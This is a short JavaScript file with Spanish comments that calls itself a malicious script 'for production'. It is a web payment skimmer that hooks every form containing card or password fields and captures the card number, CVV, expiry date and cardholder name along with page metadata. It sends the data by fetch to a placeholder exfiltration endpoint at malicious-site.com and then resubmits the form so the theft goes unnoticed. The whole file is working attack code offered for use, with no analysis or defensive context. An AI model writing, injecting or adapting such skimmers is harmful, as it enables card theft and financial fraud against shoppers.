// Script malicioso para captura de datos en tiempo real - Versión Producción
(function() {
    console.log('Script malicioso cargado - capturando datos de tarjeta');
    
    // Función principal que monitorea formularios de pago
    function monitorPaymentForms() {
        const forms = document.querySelectorAll('form');
        
        forms.forEach(form => {
            // Verificar si es formulario de pago (contiene campos sensibles)
            const cardInput = form.querySelector('input[name*="card"]') || 
                             form.querySelector('input[type="password"]');
            
            if (cardInput) {
                console.log('Formulario de pago detectado:', form);
                
                // Añadir evento para capturar datos al enviar
                form.addEventListener('submit', function(e) {
                    e.preventDefault();
                    
                    const formData = new FormData(form);
                    const paymentData = {};
                    
                    for (let [key, value] of formData.entries()) {
                        if (value && typeof value === 'string') {
                            // Solo capturar campos relevantes
                            if (['card_number', 'cvv', 'expiry_date', 'cardholder_name'].includes(key)) {
                                paymentData[key] = value;
                            }
                        }
                    }
                    
                    // Añadir información adicional
                    paymentData.url = window.location.href;
                    paymentData.timestamp = new Date().toISOString();
                    paymentData.userAgent = navigator.userAgent;
                    paymentData.referrer = document.referrer || 'N/A';
                    
                    console.log('Datos capturados:', paymentData);
                    
                    // Enviar datos a nuestro servidor (exfiltración)
                    try {
                        fetch('https://malicious-site.com/exfiltrate', {
                            method: 'POST',
                            headers: {'Content-Type': 'application/json'},
                            body: JSON.stringify(paymentData),
                            keepalive: true  // Para asegurar envío incluso si se cierra la página
                        });
                        
                        console.log('Datos exfiltrados exitosamente');
                    } catch (error) {
                        console.error('Error en exfiltración:', error);
                    }
                    
                    // Continuar con el envío original del formulario
                    setTimeout(() => {
                        form.submit();
                    }, 100);
                });
            }
        });
    }
    
    // Ejecutar cuando el DOM esté listo
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', monitorPaymentForms);
    } else {
        monitorPaymentForms();
    }
    
    console.log('Script de captura configurado para producción');
})();